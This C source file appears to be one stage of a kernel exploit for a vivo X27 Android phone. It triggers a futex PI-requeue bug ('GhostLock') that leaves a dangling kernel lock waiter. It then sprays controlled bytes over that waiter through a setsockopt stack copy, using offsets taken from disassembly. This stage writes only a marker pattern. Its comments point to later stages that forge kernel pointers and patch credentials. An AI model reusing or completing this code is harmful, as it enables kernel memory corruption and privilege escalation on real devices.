/* x27_canary.c — vivo X27 (PD1838 / SM6150 / 4.14.117-perf+) S1 G3 canary
 *
 * Stage: S1 of the bring-up sequence (docs/appendix/original-guide.md §6):
 *   "push canary -> G3 编排跑通（EDEADLK <= 32 次，无 panic）"
 *
 * WHAT THIS BINARY PROVES
 *   [A] the 3-thread GhostLock PI-requeue choreography reaches EDEADLK within
 *       <= 32 CMP_REQUEUE_PI tries on this kernel (no panic);
 *   [B] after the EDEADLK rollback WAIT_REQUEUE_PI returns nonzero, the parent
 *       sees requeue_complete=1 and the owner acquires the chain (the same
 *       gate triple the Y7s writer uses);
 *   [C] the IPv4 MCAST_JOIN_SOURCE_GROUP(46) / 0x108 carrier is accepted by
 *       the syscall path and rejected by construction:
 *       setsockopt -> -1 / EADDRNOTAVAIL(-99), because buf+0x08 and buf+0x88
 *       ("family" slots at do_ip_setsockopt sp+0x28 / sp+0xA8) are not 2.
 *
 * WHAT IT DELIBERATELY DOES NOT DO
 *   no kernel pointer is forged, no cred patch, no misc bridge, no
 *   sched_setattr trigger, no fd install.  The payload is the 0xAAAA marker
 *   pattern from g3_build_canary() (src/g3_layout_x27.h).
 *
 * STOP-LINE / LIMITS (must be read before any device run)
 *   - The absolute window address is NOT measured at runtime on X27:
 *     perf_event_open -> EACCES (perf_event_paranoid=3) and there is no
 *     pstore (/sys/fs/pstore, /proc/pstore absent).  The window is taken from
 *     static disassembly only: docs/reference/device-x27.md §1.1
 *     (E = stack top - 0x140, W = E - 0x210, waiter = W + 0x80; a 16 KiB
 *     thread stack puts W at in-page 0x3CB0).  S2 (read-back / location
 *     proof) stays open — see the doc's "未完成项".
 *   - <= 32 tries without EDEADLK or 10 min without progress -> stop, back to
 *     static analysis.  Clean requeue (ret > 0) -> abort, NEVER stamp.
 *   - LEAK+PARK: after the EDEADLK hit the waiter thread never exits again
 *     (do_exit walks the dangling pi chain -> panic, Y7s-proven).  The stamp
 *     thread makes no syscall after setsockopt; main logs and then parks.
 *     The process is meant to stay alive until the device is rebooted.
 *   - One experiment per boot (SAFETY.md S3).  Never re-run on a failed boot.
 *
 * Usage
 *   ./x27_canary                 # gates [A][B], then the carrier stamp [C]
 *   ./x27_canary --route-only    # gates [A][B] only, no stamp
 */
#define _GNU_SOURCE
#include <errno.h>
#include <netinet/in.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#include "target_x27.h"
#include "g3_layout_x27.h"

/* ---- futex ABI (mainline 4.14 values; same on X27/Y7s/X70) ---------- */
#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG 128
#endif
#define FUTEX_WAIT_REQUEUE_PI  11
#define FUTEX_CMP_REQUEUE_PI   12
#define FUTEX_LOCK_PI           6
#define FUTEX_UNLOCK_PI         7
#define FUTEX_WAKE              1
#define OP_PRIV(op) ((op) | FUTEX_PRIVATE_FLAG)

#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif

#define ROUTE_WAIT_SECONDS  2
#define ROUTE_TRIES        32
#define STAMP_WAIT_MS   20000

/* ---- state ---------------------------------------------------------- */
static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, waiter_waiting, owner_armed, owner_chain_done;
static atomic_int requeue_complete, waiter_wait_ok;
/* telemetry only: the stamp thread publishes via atomics, main does logging */
static atomic_int g_stage_lock_errno;   /* waiter LOCK_PI(chain) errno        */
static atomic_int g_stage_wait_ret;     /* WAIT_REQUEUE_PI return value       */
static atomic_int g_stage_wait_errno;   /* ... and its errno                  */
static atomic_int g_stamp_done;         /* 0 idle, 1 stamped, 2 abort, 3 skip */
static atomic_int g_stamp_rc;
static atomic_int g_stamp_errno;
static int g_route_only;

static long futex_op(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                     uint32_t *uaddr2, uint32_t val2)
{
    return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val2);
}

/* Pure userspace relax/spin: no syscall, no exit (aarch64: yield, x86 host: pause) */
static inline void cpu_relax(void)
{
#if defined(__aarch64__)
    __asm__ volatile("yield" ::: "memory");
#else
    __asm__ volatile("pause" ::: "memory");
#endif
}

/* Used after the stamp / on a hit: this thread must never syscall or exit. */
static void park_forever(void)
{
    for (;;) cpu_relax();
}

/* Startup check of the shared slot table + canary payload (dummy geometry:
 * only the alignment relations matter, no device address is involved). */
static int layout_selftest(void)
{
    struct g3_geo g;
    unsigned char tb[G3_W_SIZE], cb[G3_W_SIZE];
    const char *why = "";

    g3_geo_from_base(&g, 0x100000000ULL, 0x200000000ULL, 0xE9);
    g3_build(&g, tb);
    if (g3_verify(&g, tb, &why) != 0) {
        fprintf(stderr, "[canary] layout selftest FAIL: %s\n", why);
        return -1;
    }
    g3_build_canary(cb);
    if (g3_canary_check(cb, &why) != 0) {
        fprintf(stderr, "[canary] canary selftest FAIL: %s\n", why);
        return -1;
    }
    return 0;
}

/* ---- waiter thread: staging + the one carrier stamp ------------------ */
static void *waiter_thread(void *unused)
{
    (void)unused;
    long ret;

    /* Socket is created BEFORE staging: after the stamp this thread must
     * never enter the kernel again, so the only syscall left is setsockopt. */
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) {
        fprintf(stderr, "[waiter] socket errno=%d -> ABORT, nothing staged\n", errno);
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    errno = 0;
    ret = futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0);
    atomic_store(&g_stage_lock_errno, ret == 0 ? 0 : errno);

    atomic_store(&waiter_ready, 1);
    while (!atomic_load(&owner_armed)) { usleep(1000); }

    {
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        ts.tv_sec += ROUTE_WAIT_SECONDS;

        atomic_store(&waiter_waiting, 1);
        errno = 0;
        ret = futex_op(&f_wait, OP_PRIV(FUTEX_WAIT_REQUEUE_PI), 0, &ts,
                       &f_pi_target, 0);
        /* GhostLock: after the parent's EDEADLK rollback pi_blocked_on is
         * dangling; a clean ret == 0 means the target was acquired -> no
         * ghost, must NOT open the stamp gate. */
        atomic_store(&g_stage_wait_ret, (int)ret);
        atomic_store(&g_stage_wait_errno, errno);
        atomic_store(&waiter_wait_ok, ret == 0 ? -1 : 1);
    }

    /* From here to the stamp the only kernel entries allowed on this thread
     * are the futex calls that build the ghost and the stamp itself. */
    while (atomic_load(&requeue_complete) == 0) cpu_relax();
    (void)futex_op(&f_pi_chain, OP_PRIV(FUTEX_UNLOCK_PI), 0, NULL, NULL, 0);
    while (atomic_load(&owner_chain_done) == 0) cpu_relax();

    if (atomic_load(&requeue_complete) != 1 ||
        atomic_load(&waiter_wait_ok) != 1 ||
        atomic_load(&owner_chain_done) != 1) {
        atomic_store(&g_stamp_done, 2);
        return NULL;
    }

    if (g_route_only) {
        atomic_store(&g_stamp_done, 3);
        park_forever();
    }

    /* ---- [C] the one stamp: IPv4 MCAST_JOIN_SOURCE_GROUP, 0x108 bytes ----
     * Runs on THIS thread: the syscall entry SP equals the futex syscall's,
     * so do_ip_setsockopt's copy (sp+0x20, w2=0x108) lands at W = E - 0x210,
     * overlapping rt_mutex_waiter at W+0x80 (docs/reference/device-x27.md
     * §1.1).  Marker payload only. */
    {
        unsigned char buf[G3_W_SIZE];
        int rc, serr;

        g3_build_canary(buf);

        /* clear need_resched right before the copy (same as the Y7s writer);
         * sched_yield keeps its frame far above the window */
        (void)sched_yield();

        errno = 0;
        rc = setsockopt(fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, buf,
                        (socklen_t)sizeof(buf));
        serr = errno;

        /* ==== NOTHING BELOW THIS LINE MAY ENTER THE KERNEL OR EXIT ==== */
        atomic_store(&g_stamp_rc, rc);
        atomic_store(&g_stamp_errno, serr);
        atomic_store(&g_stamp_done,
                     (rc == -1 && serr == EADDRNOTAVAIL) ? 1 : 2);
        park_forever();
    }
    return NULL;
}

/* ---- owner thread: takes target, then blocks on chain (PI cycle) ----- */
static void *owner_thread(void *unused)
{
    (void)unused;
    long ret;

    errno = 0;
    ret = futex_op(&f_pi_target, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0);
    if (ret != 0) {
        fprintf(stderr, "[owner] LOCK_PI(target) errno=%d\n", errno);
    }
    while (!atomic_load(&waiter_ready)) { usleep(1000); }
    atomic_store(&owner_armed, 1);

    errno = 0;
    ret = futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0);
    fprintf(stderr, "[owner] LOCK_PI(chain) ret=%ld errno=%d\n", ret, errno);
    atomic_store(&owner_chain_done, ret == 0 ? 1 : -1);
    for (;;) sleep(1);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && strcmp(argv[1], "--route-only") == 0) g_route_only = 1;

    fprintf(stderr,
        "X27 S1 G3 canary (vivo X27 PD1838, %s)\n"
        "  mode=%s  STOP-LINE: <=%d EDEADLK tries, no panic; clean requeue aborts;\n"
        "  never re-run on the same boot; the process parks after a hit.\n",
        X27_KERNEL_RELEASE, g_route_only ? "route-only" : "route+stamp",
        ROUTE_TRIES);

    if (layout_selftest() != 0) return 2;

    /* No KASLR/stack probe here: perf_event_open is denied on this build and
     * no pstore exists; the window comes from static disassembly (§1.1). */
    fprintf(stderr, "[canary] layout selftable=ok; window (static) W=in-page 0x%x "
                    "waiter=W+0x%x family@0x08/0x88 != AF_INET\n",
            G3_W_INPAGE, G3_WAITER_OFF);

    pthread_t waiter, owner;
    if (pthread_create(&waiter, NULL, waiter_thread, NULL) != 0 ||
        pthread_create(&owner, NULL, owner_thread, NULL) != 0) {
        fprintf(stderr, "[canary] pthread_create failed\n");
        return 2;
    }

    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_armed))
        usleep(1000);
    usleep(250000);   /* let the owner block on chain */

    long ret = -1;
    int eno = 0, tries = 0, hit = 0;
    for (tries = 1; tries <= ROUTE_TRIES; tries++) {
        errno = 0;
        ret = futex_op(&f_wait, OP_PRIV(FUTEX_CMP_REQUEUE_PI), 1, (void *)1,
                       &f_pi_target, 0);
        eno = errno;
        if (ret < 0 && eno == EDEADLK) {
            fprintf(stderr, "[route] GhostLock EDEADLK hit at try=%d\n", tries);
            atomic_store(&requeue_complete, 1);
            (void)futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
            hit = 1;
            break;
        }
        if (ret > 0) {   /* clean requeue: no dangling waiter, NEVER stamp */
            fprintf(stderr, "[route] clean requeue ret=%ld - abort, no stamp\n", ret);
            break;
        }
        if (eno != EAGAIN && eno != ETIMEDOUT && eno != 0) break;
        usleep(5000);
    }

    if (!hit) {
        fprintf(stderr, "[route] STOP-LINE: no EDEADLK within %d tries "
                        "(ret=%ld errno=%d) - nothing stamped\n", ROUTE_TRIES, ret, eno);
        atomic_store(&requeue_complete, -1);
        f_wait = 1;
        (void)futex_op(&f_wait, OP_PRIV(FUTEX_WAKE), 1, NULL, NULL, 0);
        fprintf(stderr, "CANARY: FAIL (route)\n");
        return 4;
    }

    /* wait for the waiter thread to publish the stamp (or the skip/abort) */
    {
        int i;
        for (i = 0; i < STAMP_WAIT_MS / 10; i++) {
            if (atomic_load(&g_stamp_done) != 0) break;
            usleep(10000);
        }
    }

    {
        int done = atomic_load(&g_stamp_done);
        int rc = atomic_load(&g_stamp_rc);
        int serr = atomic_load(&g_stamp_errno);
        int wret = atomic_load(&g_stage_wait_ret);
        int werr = atomic_load(&g_stage_wait_errno);

        fprintf(stderr, "=== X27 S1 CANARY REPORT ===\n");
        fprintf(stderr, "route_hit=1 tries=%d waiter_host_lock_errno=%d\n",
                tries, atomic_load(&g_stage_lock_errno));
        fprintf(stderr, "gate waiter_wait_ret=%d errno=%d (expect ret!=0) "
                        "requeue=%d owner_chain_done=%d\n",
                wret, werr, atomic_load(&requeue_complete),
                atomic_load(&owner_chain_done));

        if (done == 3) {
            fprintf(stderr, "route-only: gates PASS, stamp skipped by request\n");
            fprintf(stderr, "CANARY: PASS (route-only; process parked - reboot the device)\n");
        } else if (done == 1) {
            fprintf(stderr, "stamp rc=%d errno=%d (expect -1 / %d EADDRNOTAVAIL)\n",
                    rc, serr, EADDRNOTAVAIL);
            fprintf(stderr, "CANARY: PASS (process parked - reboot the device)\n");
        } else {
            fprintf(stderr, "stamp rc=%d errno=%d done=%d (expect -1 / %d)\n",
                    rc, serr, done, EADDRNOTAVAIL);
            fprintf(stderr, "CANARY: FAIL (stamp gate)\n");
        }
    }

    /* LEAK+PARK: the waiter thread holds the ghost on its kernel stack and
     * must never exit; main stays alive as the logger until the reboot. */
    fprintf(stderr, "[canary] PARKED: do not kill this process; reboot the device\n");
    for (;;) sleep(30);
    return 0;
}
